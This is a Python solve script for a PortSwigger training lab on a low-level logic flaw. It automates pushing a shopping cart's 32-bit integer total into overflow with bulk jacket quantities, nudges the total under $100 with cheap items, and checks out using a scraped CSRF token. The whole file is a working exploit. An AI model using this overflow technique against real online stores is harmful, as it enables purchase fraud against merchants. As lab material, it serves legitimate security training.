#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Low-level logic flaw.

Overflows the 32-bit signed integer cart total by adding large quantities
of the jacket, then nudges the total to $0-$100 with a cheap item.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

JACKET_ID = 1
CHEAP_ID = 2
MAX_INT32 = 2_147_483_647


def get_cart_total(s, lab):
    r = s.get(f"{lab}/cart")
    m = re.search(r'Total:\s*\$(-?[0-9,.]+)', r.text)
    if m:
        return float(m.group(1).replace(",", ""))
    return None


def add_item(s, lab, product_id, quantity):
    s.post(f"{lab}/cart", data={
        "productId": product_id,
        "redir": "PRODUCT",
        "quantity": quantity,
    })


def solve(lab, session_cookie, budget=100.0):
    s = requests.Session()
    s.cookies.set("session", session_cookie)
    s.verify = False

    total = get_cart_total(s, lab)
    print(f"[*] Starting total: ${total}")

    # Phase 1: overflow the total by adding jacket in batches of 99
    print("[*] Overflowing cart total with jacket quantity...")
    iterations = 0
    while total is None or total > 0:
        add_item(s, lab, JACKET_ID, 99)
        total = get_cart_total(s, lab)
        iterations += 1
        if iterations % 20 == 0:
            print(f"  [{iterations * 99} units] Total: ${total}")
        if iterations > 300:
            print("[-] Too many iterations — check product ID.")
            return

    print(f"[+] Overflow achieved! Total: ${total}")

    # Phase 2: add cheap items to bring total to (0, budget]
    print("[*] Adding cheap items to nudge total into budget...")
    cheap_total = get_cart_total(s, lab)
    r = s.get(f"{lab}/")
    # Try to find cheap item price
    while cheap_total is None or cheap_total <= 0 or cheap_total > budget:
        add_item(s, lab, CHEAP_ID, 1)
        cheap_total = get_cart_total(s, lab)
        if cheap_total and cheap_total > budget:
            print(f"  Total ${cheap_total} exceeded budget — overshot, adjust manually.")
            break

    print(f"[*] Final total: ${cheap_total}")

    if cheap_total and 0 < cheap_total <= budget:
        r = s.get(f"{lab}/cart")
        csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
        if csrf:
            s.post(f"{lab}/cart/checkout", data={"csrf": csrf.group(1)})
            print("[+] Order placed — lab solved!")
    else:
        print("[!] Manual adjustment needed to land total in (0, 100].")


def main():
    parser = argparse.ArgumentParser(description="Solve Low-Level Logic Flaw lab")
    parser.add_argument("lab_url")
    parser.add_argument("session")
    args = parser.parse_args()
    solve(args.lab_url.rstrip("/"), args.session)


if __name__ == "__main__":
    main()
